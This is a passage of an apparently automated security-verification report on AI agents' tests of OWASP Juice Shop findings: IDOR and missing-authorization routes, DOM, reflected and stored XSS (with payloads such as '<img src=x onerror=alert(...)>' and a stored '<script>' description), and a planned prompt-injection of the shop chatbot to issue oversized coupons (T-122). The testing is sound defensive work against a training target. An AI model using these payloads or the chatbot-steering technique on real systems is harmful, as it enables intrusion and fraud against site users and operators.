clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 4 (observed). Confirms existing reviews exist on product 1 authored by admin and basil, establishing review ids exist, but these are not owned by a controllable test account.
QA interpretation from review 1. Step 5 (open). Attempt to create a marker review via PUT was refused by the harness; no account-1-owned review was ever established for use as the PATCH target.
QA interpretation from review 1. Step 9 (observed). Source confirms PATCH /rest/products/reviews is registered with only security.isAuthorized() and no ownership check visible at route registration, consistent with the hypothesis but not yet confirmed by an actual cross-account write.
QA interpretation from review 2. Step 9 (observed). Source confirms PATCH /rest/products/reviews is registered with security.isAuthorized() only, no ownership check, matching the hypothesis at the code level.
QA interpretation from review 2. Step 5 (open). Attempts to create an account-1-owned review via PUT /rest/products/:id/reviews were refused by the harness as out of scope, and derive_request for the same route was also refused, leaving no controllable victim review id to target with the cross-account PATCH.
QA interpretation from review 2. Step 4 (observed). GET /rest/products/1/reviews shows only reviews owned by admin@juice-sh.op and basil@juice-sh.op, identities not under test control, so targeting them was correctly avoided.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-079"></a>
<details>
<summary>T-079: test plan, the test agent's explanation, evidence review</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-035 sent POST /api/BasketItems, answered 500.

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /api/Addresss/:id
  hypothesis: A token for one user can update and reassign an address owned by another user because the PUT handler
    only scopes via appendUserId, not by filtering the update query by UserId.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-098"></a>
<details>
<summary>T-098: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/user/authentication-details
  hypothesis: An authenticated non-admin account reaches the authentication-details endpoint that returns all users'
    records; without credentials the same request should be rejected.
```

**Test agent's explanation** (not proof)

```text
The only access-control comparison the tooling supports for this route is signed_in (account-1) vs without-credentials, which showed 200 vs 401 — proving only that authentication is required, not that the response body contains other users' records. A reference-to-admin comparison was refused because no test_resource is configured for this finding, and a direct account-1 vs account-2 body comparison is outside the supported plan_test kinds (resource/owner/reference/signed_in/existing) for this proof method; http_request to the endpoint itself was refused as not a standalone read for an exposure finding. No tool path remains to prove that account-1's 200 response actually contains account-2's or other users' records, so the cross-identity over-exposure cannot be confirmed with the available controls, nor can it be ruled out given the confirmed-auth-required 200 response.
```

**Other observations** (not verified)

```text
Step 2 (account-1, 200, 8976 bytes) vs step 3 (no credentials, 401, 972 bytes) only establishes that authentication is required for this endpoint; body content was withheld by the controller so it cannot be inspected directly.
plan_test with reference=admin-1 was refused for lack of a configured test_resource; http_request directly to the endpoint was refused as the exposure finding's dedicated comparison framework does not support it as a standalone read.
QA's suggested account-1 vs account-2 identical-body comparison could not be executed because plan_test's access-control kinds do not offer a two-non-admin-identity body-equality check for this proof method.
Experiment without proof: the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (open). account-1 authenticated request returns 200 with body withheld from reviewer; content could not be independently inspected
QA interpretation from review 1. Step 3 (observed). Unauthenticated request returns 401, establishing only that auth is required, not whether the response over-exposes other users' data
QA interpretation from review 1. Step 6 (open). Attempt to use admin-1 as a reference identity for comparison was refused by tooling as not a valid proof path
QA interpretation from review 2. Step 5 (observed). Comparison of account-1 (200) vs unauthenticated (401) establishes only that authentication is required, not that the response body contains other users' records.
QA interpretation from review 2. Step 6 (open). Attempt to compare account-1 against admin-1 reference was refused by tooling; no supported plan_test kind exists to compare two non-admin identities' response bodies for this exposure finding.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-118"></a>
<details>
<summary>T-118: test plan, the test agent's explanation, evidence review</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-079 sent POST /api/Addresss, answered 201; T-035 sent POST /api/BasketItems, answered 500.

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Recycles/:id
  hypothesis: GET /api/Recycles/:id returns any user's recycle record without authentication, breaking owner-only
    access.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: the owner's read does not show the marker. Agent's claim: The Recycle model (models/recycle.ts) has no free-text field capable of storing an arbitrary marker string (only UserId, AddressId, quantity, isPickup, and a DATE-typed date field, which rejects string values and is nulled). Despite this limitation, the access-control behavior itself was directly observed: account-2 created recycle record id=10 via POST /api/Recycles (step 2). The owner (account-2) read it back at GET /api/Recycles/10 (step 3) getting status 200 with the full record. The identical request sent with no authentication role at all (step 4) returned status 200 with the byte-identical body (same sha256), and the same request sent as a different normal account, account-1 (step 5), also returned the identical body. This directly demonstrates that GET /api/Recycles/:id requires no authentication and returns any record regardless of caller identity, confirming CWE-639: any user's (or no user's) recycle record is returned to any caller by id. The marker-based contrast could not be completed because the underlying data model provides no text field to carry it, which is a data-model limitation rather than a gap in the observed vulnerability -- the unauthenticated and cross-account reads returning the exact same body as the owner's read is itself conclusive proof of the access-control defect.
```

**Other observations** (not verified)

```text
Recycle model (models/recycle.ts) has no string/text field suitable for carrying an opaque marker value; quantity/AddressId/isPickup are typed, and date is a DATE column that nulls out non-date strings, which prevented a marker-based contrast but did not affect the core access-control observation.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 7 (observed). Source confirms GET /api/Recycles/:id (server.ts:418) is registered without security.isAuthorized() or any auth middleware, unlike the adjacent POST route, establishing the code-level root cause.
QA interpretation from review 1. Step 3 (observed). Owner (account-2) created record id=10 and read it back successfully at GET /api/Recycles/10, establishing the baseline record content.
QA interpretation from review 1. Step 4 (observed). Unauthenticated GET /api/Recycles/10 returned status 200 with byte-identical body (same sha256) to the owner's read, demonstrating no auth is enforced.
QA interpretation from review 1. Step 5 (observed). A different unrelated account (account-1) reading the same id also got the byte-identical body, ruling out any per-user filtering and confirming cross-account access to another user's record.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-106"></a>
<details>
<summary>T-106: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
This run only covers variant logs-1 (GET /support/logs/:file). Proving it requires a real log filename, normally obtained from the /support/logs directory index. However, /support/logs (the index route) is not part of this finding's declared route set, and the controller refused both a direct request to it and a derive_request based on it (no recorded evidence of a GET to that path). Without an evidenced filename, GET /support/logs/:file cannot be constructed with a concrete path, and plan_test for access-control requires every placeholder filled in. No fabricated filename can be treated as evidenced, so the cross-identity-contrast proof for this variant cannot be executed within the allowed evidence and route constraints.
```

**Other observations** (not verified)

```text
The finding's declared route /support/logs/:file requires a concrete filename obtained from the /support/logs directory listing, but that listing route is out of scope for this variant per the controller's route-matching restriction, leaving a missing prerequisite (a known log filename) that could not be satisfied.
Prerequisite read: GET /support/logs/, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (observed). Source confirms /support/logs serves directory index via serveIndex, then accessControlChallenges middleware (non-blocking), then /support/logs/:file serves files via serveLogFiles() with no auth check.
QA interpretation from review 1. Step 7 (open). derive_request for the directory index GET /support/logs was refused since no prior recorded request evidence exists for that path, leaving no evidenced real filename to exercise GET /support/logs/:file; tester correctly reported inconclusive rather than fabricating a filename.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-120"></a>
<details>
<summary>T-120: test plan, the test agent's explanation, evidence review</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-027 sent POST /api/Products, answered 201; T-118 sent POST /api/Recycles, answered 201; T-079 sent POST /api/Addresss, answered 201; T-035 sent POST /api/BasketItems, answered 500.

**Test agent's explanation** (not proof)

```text
indicative, not proven: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066). Agent's claim: Source at server.ts:399 confirms POST /api/Products is guarded only by security.isAuthorized(), with no admin/role check, unlike e.g. /api/Challenges or /api/Hints which use denyAll(). This matches the finding's description that any authenticated user can create catalog products. However, within this session's remaining budget the plan_test tool repeatedly refused the access-control proof construction (GET /api/Products/:id and /api/Products were rejected as not matching the finding's declared route, which names only the POST), and no budget remained to execute the actual POST /api/Products write with the required marker to demonstrate the effect at runtime. The preparation data from an earlier run (account-1 created a product successfully) is prior evidence, not a step of this finding's own verification, so it cannot be cited as proof here.
```

**Other observations** (not verified)

```text
server.ts:399 shows app.post('/api/Products', security.isAuthorized()) with no role/admin check, while other sensitive collections (Challenges, Hints) explicitly use security.denyAll() for POST, supporting the finding's claim of missing access control.
Attempts to construct an access-control plan_test for this finding were refused because the tool expects the proof to use the finding's declared POST route, and GET routes for reading back the created product were not accepted as in-scope without further evidence linking them.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 9 (observed). read_source confirms server.ts:399 registers POST /api/Products with only security.isAuthorized() (no admin/denyAll check), matching the finding exactly; adjacent routes like /api/Challenges and /api/Hints use denyAll() by contrast.
QA interpretation from review 1. Step 8 (open). derive_request for GET /api/Products/:id to read back a created product was refused since search_source alone isn't accepted evidence of a declared route; no runtime POST write was executed within remaining budget to demonstrate the effect live.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-122"></a>
<details>
<summary>T-122: test plan, the test agent's explanation, evidence review</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-027 sent POST /api/Products, answered 201; T-118 sent POST /api/Recycles, answered 201; T-079 sent POST /api/Addresss, answered 201; T-035 sent POST /api/BasketItems, answered 500.

**Test agent's explanation** (not proof)

```text
The variant requires a reachable LLM endpoint to steer the chatbot into calling generateCoupon with an elevated discount. The only properly-formed request (step 5, with messages array as required) returned an LLM backend connection error (ECONNREFUSED 127.0.0.1:11434), confirming the chatbot's underlying model is not reachable in this environment. Without a working LLM connection, no tool-call stream, coupon code, or discount value can ever be produced, so the injection/steering attempt cannot be exercised or observed. This is a missing prerequisite (unreachable LLM endpoint), not evidence that the access-control gap is absent or present; the zod-schema/server-side cap issue noted in source remains unverified at runtime.
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (observed). read_context confirmed controls_in_place analysis text stating the discount cap exists only in prompt policy and schema description, with no server-side max enforced in the zod schema — this is analysis data, not a runtime observation.
QA interpretation from review 2. Step 5 (observed). A well-formed POST /rest/chat request with the required messages input returned an LLM backend connection error (ECONNREFUSED 127.0.0.1:11434), establishing that the chatbot's LLM endpoint is unreachable in this environment, which is a missing prerequisite for exercising the prompt-injection/coupon-tool-call hypothesis.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-032"></a>
<details>
<summary>T-032: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /api/Products
  hypothesis: Products endpoint requires no authentication, so account-1 and an anonymous caller get the identical
    listing response.
```

**Test agent's explanation** (not proof)

```text
The finding alleges unauthenticated PUT /api/Products/:id write access due to a commented-out authorization check at server.ts:538. The only proof mechanism available to this session (plan_test/http_request) refused to accept PUT /api/Products/:id as a route for this finding (no matching route among operator-declared GET routes, and no test_resource was provided). The only experiment actually executed and accepted (steps 3-7) compared GET /api/Products signed-in vs anonymous, which is Juice Shop's intentionally public product catalog listing, not the write path the finding describes. That comparison shows identical 200 responses for GET with and without credentials, which is expected for a public read endpoint and does not establish or refute whether the PUT (write) endpoint enforces authorization. Without an evidenced/derivable route or test_resource for PUT /api/Products/:id, the specific write-authorization claim in the finding cannot be exercised within this session's permitted requests. This is a missing-prerequisite situation, not a negative result: the test the finding requires was never permitted to run.
```

**Other observations** (not verified)

```text
GET /api/Products returns identical 200 content for account-1 and unauthenticated callers (steps 4-5), consistent with it being a public catalog endpoint and not indicative of the PUT write-path vulnerability.
plan_test refused a PUT /api/Products/:id request as out of scope for this finding's declared routes (step 9), and no test_resource was available to target.
QA feedback (step 8) correctly identified that the executed experiment (GET comparison) does not touch the PUT method/body or write effect the finding alleges.
Experiment proof held: steps 4, 5, 6
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 4 (observed). GET /api/Products as account-1 returns 200 with full product listing (26426 bytes).
QA interpretation from review 1. Step 5 (open). GET /api/Products without credentials returns identical 200 listing — but this is the public product catalog, not the PUT write path the finding alleges is unauthenticated; does not establish the write vulnerability.
QA interpretation from review 1. Step 6 (observed). Control path without credentials returns 500, showing the harness distinguishes auth-sensitive vs public routes, but this control was never applied to the actual PUT /api/Products/:id route.
QA interpretation from review 2. Step 5 (observed). GET /api/Products returns identical 200 response with and without credentials, confirming the product listing is intentionally public but not addressing PUT write authorization.
QA interpretation from review 2. Step 9 (open). plan_test for PUT /api/Products/:id was refused for lacking a matching declared route or test_resource, leaving the finding's core write-authorization hypothesis untested.

The finding concerns missing PUT /api/Products/:id write authorization. No PUT request was ever executed; the only accepted experiment (steps 4-6) tested GET /api/Products, a read-only route intentionally public per df-019. plan_test for the actual PUT route (step 9) was refused for lacking a matching declared route/test_resource. Yet an intermediate qa_feedback step shows reviewed_verdict 'confirmed' with proof_checked true, inconsistent with the proposed final 'inconclusive' verdict and with the absence of any write-path evidence.
Follow-up question: Since PUT /api/Products/:id could not be exercised and was explicitly refused as having no matching route/test_resource, can the verdict be anything but inconclusive due to an unmet prerequisite, rather than any confirmation?

proof_contract.routes lists only GET /api/Products, GET /api/Feedbacks, GET /api/BasketItems, GET /api/Challenges as allowed for this finding's proof; the PUT route central to the hypothesis is absent, so the tooling never authorized testing the actual vulnerable input/effect (a write with a changed body).
Follow-up question: Is the absence of the PUT route from proof_contract.routes the reason this finding must be reported inconclusive with an unmet prerequisite, rather than relying on unrelated GET comparisons?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-107"></a>
<details>
<summary>T-107: test plan, the test agent's explanation, evidence review</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-079 sent POST /api/Addresss, answered 201; T-035 sent POST /api/BasketItems, answered 500.

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/order-history
  hypothesis: Account-1 registered with a vowel-variant of account-2's email (bender@juice-sh.op -> bondor@juice-sh.op)
    will receive account-2's order history instead of its own.
```

**Test agent's explanation** (not proof)

```text
Source confirms the vulnerable mechanism at routes/orderHistory.ts:17 (orders looked up by vowel-masked email, allowing collisions). However, neither available normal account (account-1, account-2) has any existing orders (steps 4, 8 both returned empty data), so there is no normal-account victim to target. The only account with orders is admin-1 (step 7), a privileged role, and this finding's proof requires a normal-account victim with orders plus the ability to register a vowel-variant email as a normal attacker account — a capability not available in this harness (the run's fixed identities account-1/account-2/admin-1 cannot be freely re-registered with an attacker-chosen email). Without a reachable victim-with-orders normal account or a registration route to create a vowel-variant attacker identity, the cross-identity-contrast proof cannot be executed; this is a missing prerequisite, not a negative result.
```

**Other observations** (not verified)

```text
routes/orderHistory.ts:17 masks vowels with '*' before querying orders by email, which is the mechanism the finding describes
admin-1 (privileged) has two orders stored under masked key *dm*n@j**c*-sh.*p, but using a privileged account as the 'victim' does not satisfy the finding's normal-account cross-identity proof requirement
account-1 and account-2 (the available normal accounts) both have empty order history, so no normal-account victim with orders exists to test against
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/order-history, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 4 (observed). account-2 (bender@juice-sh.op) GET /rest/order-history returned an empty data array, establishing that this particular account has no orders to use as a victim record.
QA interpretation from review 1. Step 2 (observed). Confirms account-2 identity is bender@juice-sh.op, the only identity whose order history was checked before concluding the prerequisite is unmet.
QA interpretation from review 2. Step 7 (observed). Only admin-1 (a privileged identity) has existing orders; both non-privileged test identities (account-1, account-2) returned empty order histories (steps 4, 8), so no normal-account victim-with-orders exists in this harness.
QA interpretation from review 2. Step 5 (observed). Source confirms the vulnerable vowel-masking lookup at routes/orderHistory.ts:16-17, establishing the mechanism but not runtime exploitation against a reachable victim.
QA interpretation from review 2. Step 8 (open). No action in the available toolset (no registration/account-creation action) allows creating a new attacker identity with an attacker-chosen vowel-variant email to target admin-1's or another account's email, so the cross-identity collision cannot be executed within this harness's fixed identities.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-067"></a>
<details>
<summary>T-067: test plan, the test agent's explanation, evidence review</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-027 sent POST /api/Products, answered 201; T-118 sent POST /api/Recycles, answered 201; T-079 sent POST /api/Addresss, answered 201; T-035 sent POST /api/BasketItems, answered 500.

**Test agent's explanation** (not proof)

```text
indicative, not proven: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066). Agent's claim: Source confirms /rest/web3/submitKey is registered without any authentication middleware (step 1-3), and an unauthenticated POST to it was accepted and processed by the handler (step 5), returning a structured challenge-status response rather than a 401/403 rejection for lack of credentials. This proves the route is reachable by anonymous callers as the finding states. However, the handler's actual effect is limited to comparing the submitted value against a hardcoded demo private key and toggling a public demo challenge flag (routes/checkKeys.ts) — it does not read or modify any user-owned data, so there is no cross-identity data exposure or state change to demonstrate via the access-control proof method requested (cross-identity-contrast requires a sensitive per-user resource, which this route lacks). No confirmed exploit of user data could be constructed within the declared proof method's requirements.
```

**Other observations** (not verified)

```text
The endpoint's sensitivity is limited to a gamified demo challenge (nftUnlockChallenge), not real user/account data; missing auth is real but the impact is a CTF-style flag, not a sensitive-data or privilege breach.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 4 (observed). Source of routes/checkKeys.ts shows the handler only compares a submitted value against a hardcoded demo mnemonic-derived key and toggles a public CTF challenge flag; no user-owned or sensitive resource is read or modified.
QA interpretation from review 1. Step 5 (observed). Unauthenticated POST to /rest/web3/submitKey was accepted and processed (401 business-logic response, not an auth rejection), confirming the route is reachable without credentials but only returns challenge-status data.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-028"></a>
<details>
<summary>T-028: test plan, the test agent's explanation, evidence review</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-027 sent POST /api/Products, answered 201; T-118 sent POST /api/Recycles, answered 201; T-079 sent POST /api/Addresss, answered 201; T-035 sent POST /api/BasketItems, answered 500.

**Test agent's explanation** (not proof)

```text
DOM XSS confirmed: navigating to /#/search?q=<img src=x onerror=alert(...)> caused the payload to execute in the browser, with the alert dialog firing the marker value, proving q is rendered unsanitized via innerHTML as described in the finding.
```

**Other observations** (not verified)

```text
Product descriptions from the API are also noted as trusted the same way per the finding description, but only the q-parameter search variant was tested here.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Needs-attention after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-028-255b5d724b0d7760-dom-xss-http-1.png`, `evidence/T-028-255b5d724b0d7760-dom-xss-http-2.png`.

```text
Repeated issues without improvement; correction loop stopped.

Open issues:
- variant-001: The request panel shows 'GET / HTTP/1.1' (the plain homepage) while the Outcome line claims this step is 'navigating to payload URL' with q=<img src=x onerror=alert(marker)>.
- variant-001: The explanation says only the initial page load was captured and execution was observed live, but does not clarify why the HAR capture (which should have recorded the actual hash-routed request with the q parameter, since it's the navigati…
```

</details>

<a id="details-t-029"></a>
<details>
<summary>T-029: test plan, the test agent's explanation, evidence review</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-027 sent POST /api/Products, answered 201; T-118 sent POST /api/Recycles, answered 201; T-079 sent POST /api/Addresss, answered 201; T-035 sent POST /api/BasketItems, answered 500.

**Test agent's explanation** (not proof)

```text
indicative, not proven: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066). Agent's claim: Backend /rest/track-order/:id echoes the id parameter completely unencoded (step 8: '<img src=x onerror=alert(1)>' returned verbatim in JSON), confirming the server-side precondition for the finding. However, two independent browser_check attempts against the track-result page with the same payload pattern (steps 1 and 10) did not result in script execution (executed:false, no dialogs, no execution_contexts). This means the required browser-execution proof for an XSS verdict was not achieved, despite the unencoded backend reflection being demonstrated.
```

**Other observations** (not verified)

```text
routes/trackOrder.ts echoes req.params.id unencoded into JSON when reflectedXssChallenge is enabled (no stripping regex applied) - confirmed via direct GET
Two browser_check attempts at /track-result?id=<payload> did not execute the alert, despite the backend returning the unsanitized value
Could not confirm via check_prerequisite whether the DOM actually received the unmodified markup (capability error on both attempts)
Prerequisite read: GET /track-result?id=%3Cimg%20src=x%20onerror=alert('vrf3b39a7b7'.concat('66cef18b'))%3E, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/track-order/%3Cimg src=x onerror=alert(1)%3E, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 1 (observed). browser_check against /track-result?id=<payload> showed executed:false, no execution_contexts/dialogs, consistent with server-side stripping of non-word characters.
QA interpretation from review 1. Step 4 (open). Source shows the stripping regex only applies when challenges.reflectedXssChallenge is disabled; when enabled, the id is merely truncated to 60 chars with no character filtering, leaving the injection vector open. Whether this flag is active at runtime was not verified.
QA interpretation from review 2. Step 8 (observed). Backend /rest/track-order/:id echoes the payload '<img src=x onerror=alert(1)>' completely unencoded in JSON, confirming the server-side reflection precondition for the finding.
QA interpretation from review 2. Step 1 (open). browser_check against /track-result?id=... did not show script execution; final_url shows the query string was placed before the '#' fragment, raising doubt whether the Angular route ever received the id param as intended, rather than ruling out the sanitizer bypass.
QA interpretation from review 2. Step 10 (open). Repeat browser_check with a different nonce produced the same non-execution result, consistent with the same routing/query-placement issue rather than a confirmed absence of the vulnerability.

The app uses hash-based routing (final_url ends in '...%3E#/'), meaning the 'id' query parameter was appended before the '#' fragment rather than after it. Angular's router with HashLocationStrategy reads query params from within the fragment (e.g. /#/track-result?id=...), not from the document's top-level search string. This could fully explain executed:false in steps 1 and 10 independent of any sanitization, since the component may never have received the payload as its 'id' param at all.
Follow-up question: Can you re-run browser_check with the payload placed inside the hash fragment, e.g. path '/#/track-result?id=%3Cimg%20src=x%20onerror=alert(...)%3E', so the Angular router actually binds the malicious id to the component before concluding whether bypassSecurityTrustHtml leads to execution?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-093"></a>
<details>
<summary>T-093: test plan, the test agent's explanation, evidence review</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-066 sent POST /api/Products, answered 201; T-118 sent POST /api/Recycles, answered 201; T-079 sent POST /api/Addresss, answered 201; T-035 sent POST /api/BasketItems, answered 500.

**Test agent's explanation** (not proof)

```text
indicative, not proven: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066). Agent's claim: The stored XSS sink was confirmed at the storage layer: a product description containing an unescaped <script>alert('vrfe5e13ef6'.concat('9f4254a5'))</script> payload was stored via POST /api/Products (step 3) and is served back verbatim via the product search API (step 7), confirming the model stores the description unsanitized when restfulXssChallenge is enabled, matching the finding's described sink at models/product.ts:61. However, repeated browser_check attempts against the search-results page and the product detail page (steps 4, 5, 10) did not report a completed, unblocked execution of the payload — the headless proof browser's requests were repeatedly obstructed by socket.io polling failures/timeouts unrelated to the payload itself, so no execution_contexts or dialogs confirming alert() firing were ever observed. Per the rules, a confirmed XSS verdict requires a browser_check in which the payload actually executed; that could not be established here despite exhausting the available browser_check attempts and step budget. The vulnerability (unsanitized stored description) is demonstrated at the data layer, but in-browser script execution was not proven.
```

**Other observations** (not verified)

```text
Product created with raw <script> payload in description field, stored and returned unescaped by /rest/products/search (steps 3, 7), consistent with the unsanitized setter at models/product.ts:61 when restfulXssChallenge is enabled.
Multiple browser_check attempts against /#/search and /#/product/59 pages failed to complete an unblocked render due to socket.io polling errors/timeouts in the proof browser environment, preventing observation of actual script execution.
No alert()/dialog or execution_contexts were recorded in any browser_check attempt, so the marker payload's runtime execution remains unconfirmed.
Own test record: created with POST /api/Products, declared in server.ts, a request outside this finding's file (VER-008).
Prerequisite read: GET /#/search?q=vrfe5e13ef6-product, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /#/product/59, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/products/search, a request this finding's test needed but the assessment does not name (VER-047).
Derived request: POST /api/Products, resolved from the source for the write the agent sends or names. Reason: server.ts:399 declares it; derived by the Verifier for the write the agent sends or names (VER-008)
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 3 (observed). POST /api/Products stored an unescaped script payload in the description field verbatim, confirming the unsanitized storage sink.
QA interpretation from review 1. Step 7 (observed). GET /rest/products/search returned the stored description payload unmodified, confirming the raw value is served back to clients.
QA interpretation from review 1. Step 4 (open). browser_check on the search-results page did not confirm script execution; repeated socket.io polling failures/timeouts prevented the headless browser from completing a clean execution attempt.
QA interpretation from review 1. Step 10 (open). A second browser_check attempt with longer wait time still failed to produce execution_contexts or dialogs, and remaining test budget was exhausted before achieving an unblocked run.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-027"></a>
<details>
<summary>T-027: test plan, the test agent's explanation, evidence review</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-093 sent POST /api/Products, answered 201; T-118 sent POST /api/Recycles, answered 201; T-079 sent POST /api/Addresss, answered 201; T-035 sent POST /api/BasketItems, answered 500.

**Test agent's explanation** (not proof)

```text
indicative, not proven: declare a hypothesis and cite a reference plus a fresh test attempt. Agent's claim: The finding requires PUT /api/Products/:id to store an XSS payload in a product description. The only route available in scope for storing a payload is PUT to an existing product id, but every attempt to do so (with account-1 role, without a role, against both a pre-existing id and the finding's own self-created record id 60) was refused by the harness's write-scoping control (VER-010/VER-014), which forbids naming any existing record id in a write path. No route exists to create a product with an attacker-controlled description that does not require naming an existing id afterward, since POST /api/Products only accepted one use under VER-008 and did not include the payload (it was consumed validating record creation mechanics). As a result the payload was never stored on any product the application would render, so no browser_check against a stored payload could be performed. This is a control of the verification harness blocking the test, not a demonstrated target behavior.
```

**Other observations** (not verified)

```text
server.ts:389 shows PUT /api/Products/:id has its authorization middleware commented out, supporting the finding's premise that the route is unauthenticated, but this could not be exercised to store a payload due to harness write-path restrictions.
POST /api/Products (step 2) succeeded but was consumed without the XSS payload, and a repeat POST with the payload was refused as the finding's test record is created once.
Own test record: created with POST /api/Products, declared in server.ts, a request outside this finding's file (VER-008).
Derived request: POST /api/Products, resolved from the source for the write the agent sends or names. Reason: server.ts:399 declares it; derived by the Verifier for the write the agent sends or names (VER-008)
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
